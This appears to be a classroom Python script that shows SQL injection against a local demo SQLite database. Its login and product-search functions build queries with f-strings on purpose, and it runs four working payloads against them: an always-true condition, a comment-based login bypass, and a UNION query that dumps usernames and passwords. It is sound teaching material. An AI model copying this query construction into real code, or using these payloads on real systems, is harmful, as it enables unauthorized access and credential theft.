# =============================================================
# Task 3 - vulnerable.py
# Shows SQL injection attacks happening in real time
# Run after setup.py
# Command: python3 vulnerable.py
#
# !! WARNING !! This file is DELIBERATELY insecure.
# It exists so you can SEE the attacks with your own eyes.
# NEVER write code like this in a real application.
# =============================================================

import sqlite3

conn = sqlite3.connect('nyondo_stock.db')
conn.row_factory = sqlite3.Row


# ------------------------------------------------------------------
# VULNERABLE FUNCTION 1: search_product
#
# This function searches for products by name.
# The problem: it uses an f-string to build the SQL query.
#
# f-string means: Python builds ONE complete string by inserting
# the value of 'name' directly into the query text.
#
# Example with safe input:
#   name  = "cement"
#   query = "SELECT ... WHERE name LIKE '%cement%'"
#   This works fine.
#
# Example with attacker input:
#   name  = "' OR 1=1--"
#   query = "SELECT ... WHERE name LIKE '%' OR 1=1--%'"
#   The attacker's text became part of the SQL command.
#   The database runs the attacker's SQL.
# ------------------------------------------------------------------
def search_product(name):
    # DANGEROUS: f-string puts user input directly into the SQL
    query = f"SELECT id, name, cost_price, sell_price FROM products WHERE name LIKE '%{name}%'"

    print(f"\n  Query built: {query}")
    print(f"  (The attacker's input is now PART of the SQL command)")

    try:
        rows = conn.execute(query).fetchall()
        print(f"  Rows returned: {len(rows)}")
        for r in rows:
            cost = r['cost_price'] if isinstance(r['cost_price'], str) else f"{r['cost_price']:,.0f}"
            print(f"    -> {str(r['name']):22s}  cost_price={cost}")
        return rows
    except Exception as e:
        print(f"  Database error: {e}")
        return []


# ------------------------------------------------------------------
# VULNERABLE FUNCTION 2: login
#
# This function checks if a username and password are correct.
# The problem: both username and password are inserted with f-strings.
#
# Normal query:
#   SELECT * FROM users WHERE username='fatuma' AND password='pass456'
#   The database checks BOTH username AND password. Secure.
#
# After attack:
#   SELECT * FROM users WHERE username='admin'--' AND password='anything'
#   The -- comments out " AND password='anything'"
#   The password check NEVER RUNS.
# ------------------------------------------------------------------
def login(username, password):
    # DANGEROUS: both values inserted directly with f-string
    query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"

    print(f"\n  Query built: {query}")

    try:
        row = conn.execute(query).fetchone()
        if row:
            print(f"  LOGIN SUCCESS: {row['username']} | role: {row['role']}")
        else:
            print(f"  LOGIN FAILED: no matching user found")
        return row
    except Exception as e:
        print(f"  Database error: {e}")
        return None


# ==================================================================
# NORMAL USE - this is how the functions are supposed to work
# ==================================================================
print("=" * 60)
print("  PART 1: NORMAL USE (functions work as expected)")
print("=" * 60)

print("\n>> Normal search for 'cement':")
search_product("cement")

print("\n>> Normal login with correct password:")
login("fatuma", "pass456")

print("\n>> Login with wrong password:")
login("fatuma", "wrongpassword")


# ==================================================================
# ATTACKS - this is where injection happens
# Read each attack carefully. Look at the Query built: line.
# ==================================================================
print()
print("=" * 60)
print("  PART 2: ATTACKS - WATCH THE 'Query built:' LINE")
print("  See how the input changes the SQL command itself.")
print("=" * 60)


# ------------------------------------------------------------------
# ATTACK 1: ' OR 1=1--
#
# What the attacker types: ' OR 1=1--
#
# Step by step what this does to the query:
#
#  Normal query:
#    SELECT ... WHERE name LIKE '%cement%'
#
#  After attack:
#    SELECT ... WHERE name LIKE '%' OR 1=1--%'
#                                ^^^^^^^^^
#                     This is the attacker's addition
#
#  Breaking it down:
#  '    closes the first % string early. Now '%' is a complete value.
#  OR   adds a second condition to the WHERE clause
#  1=1  is ALWAYS TRUE. 1 always equals 1.
#       So the WHERE says: match '%' OR match (1=1)
#       Since 1=1 is always true, EVERY row passes.
#  --   starts a SQL comment. Everything after -- is ignored.
#       This removes the developer's closing ' that is still there.
#       Without --, the SQL would have a syntax error.
#
#  Result: All 5 products returned including cost_price
#  (a sales attendant should never see cost_price)
# ------------------------------------------------------------------
print()
print("-" * 60)
print("ATTACK 1: OR 1=1 - dump all products")
print("  Attacker types: ' OR 1=1--")
print("  Normal result:  0 products (no product is named that)")
print("  Actual result:")
search_product("' OR 1=1--")
print()
print("  WHY IT WORKED:")
print("  The ' closed the string. OR 1=1 is always TRUE.")
print("  Every row in the table passed the WHERE check.")
print("  -- removed the developer's closing quote.")


# ------------------------------------------------------------------
# ATTACK 2: admin'-- (login bypass)
#
# What the attacker types as username: admin'--
# What they type as password:          anything_at_all
#
# Step by step:
#
#  Normal query:
#    SELECT * FROM users WHERE username='admin' AND password='correct_password'
#
#  After attack:
#    SELECT * FROM users WHERE username='admin'--' AND password='anything_at_all'
#                                             ^^
#                              This -- starts a comment here
#
#  The -- makes the database ignore everything after it.
#  " AND password='anything_at_all'" is now a comment - it is IGNORED.
#
#  The query becomes just:
#    SELECT * FROM users WHERE username='admin'
#
#  The database only checks if the username exists.
#  Since 'admin' exists, login succeeds.
#  The attacker is inside the system as admin with NO password.
# ------------------------------------------------------------------
print()
print("-" * 60)
print("ATTACK 2: Login bypass - comment out the password check")
print("  Attacker types username: admin'--")
print("  Attacker types password: anything_at_all")
print("  Normal result:  LOGIN FAILED (wrong password)")
print("  Actual result:")
login("admin'--", "anything_at_all")
print()
print("  WHY IT WORKED:")
print("  The ' after admin closed the username string.")
print("  The -- commented out the rest of the query.")
print("  The AND password=... check was completely removed.")
print("  Logged in as admin with NO valid password.")


# ------------------------------------------------------------------
# ATTACK 3: ' OR '1'='1  (always-true login)
#
# What the attacker types as username: ' OR '1'='1
# What they type as password:          ' OR '1'='1
#
# Step by step:
#
#  Normal query:
#    WHERE username='fatuma' AND password='pass456'
#
#  After attack:
#    WHERE username='' OR '1'='1' AND password='' OR '1'='1'
#
#  '1'='1' means: does the string '1' equal the string '1'?
#  Yes, always. This is ALWAYS TRUE.
#
#  So the WHERE clause is satisfied for every user.
#  The database returns the FIRST user it finds - which is admin.
#
#  No username. No password. Admin access.
# ------------------------------------------------------------------
print()
print("-" * 60)
print("ATTACK 3: Always-true login")
print("  Attacker types username: ' OR '1'='1")
print("  Attacker types password: ' OR '1'='1")
print("  Normal result:  LOGIN FAILED")
print("  Actual result:")
login("' OR '1'='1", "' OR '1'='1")
print()
print("  WHY IT WORKED:")
print("  '1'='1' is always TRUE.")
print("  The WHERE clause passed for every row.")
print("  Database returned the first user (admin).")
print("  No real username or password needed.")


# ------------------------------------------------------------------
# ATTACK 4: UNION SELECT (steal data from a different table)
#
# What the attacker types:
#   ' UNION SELECT id, username, password, role FROM users--
#
# Step by step:
#
#  Normal query:
#    SELECT id, name, cost_price, sell_price FROM products
#    WHERE name LIKE '%cement%'
#
#  After attack:
#    SELECT id, name, cost_price, sell_price FROM products
#    WHERE name LIKE '%'
#    UNION
#    SELECT id, username, password, role FROM users--'
#
#  UNION joins the results of TWO SELECT queries together.
#  The attacker added a second SELECT that reads the USERS table.
#
#  The product search now returns:
#    - The products (as normal)
#    - PLUS all usernames and passwords from the users table
#
#  The attacker stole login credentials through a product search box.
#  This is one of the most powerful SQL injection attacks.
#
#  Note: the column count must match for UNION to work.
#  products has id, name, cost_price, sell_price (4 columns)
#  users has id, username, password, role (4 columns)
#  They match, so the attack works.
# ------------------------------------------------------------------
print()
print("-" * 60)
print("ATTACK 4: UNION - steal usernames and passwords through the search box")
print("  Attacker types: ' UNION SELECT id, username, password, role FROM users--")
print("  Normal result:  0 products (no product is named that)")
print("  Actual result:")
search_product("' UNION SELECT id, username, password, role FROM users--")
print()
print("  WHY IT WORKED:")
print("  UNION joined a second SELECT onto the first query.")
print("  The second SELECT read the users table.")
print("  Usernames and passwords appeared in the product search results.")
print("  The attacker did this through a search box.")


# ------------------------------------------------------------------
# SUMMARY
# ------------------------------------------------------------------
print()
print("=" * 60)
print("  WHAT MADE ALL 4 ATTACKS POSSIBLE?")
print("=" * 60)
print()
print("  ONE SINGLE MISTAKE in both functions:")
print()
print("  query = f\"SELECT ... WHERE name LIKE '%{name}%'\"")
print()
print("  The f-string mixed the developer's SQL and the user's input")
print("  into one string. The database cannot tell them apart.")
print("  Whatever the user types becomes part of the SQL command.")
print()
print("  Next: run 'python3 secure.py' to see the fix.")

conn.close()
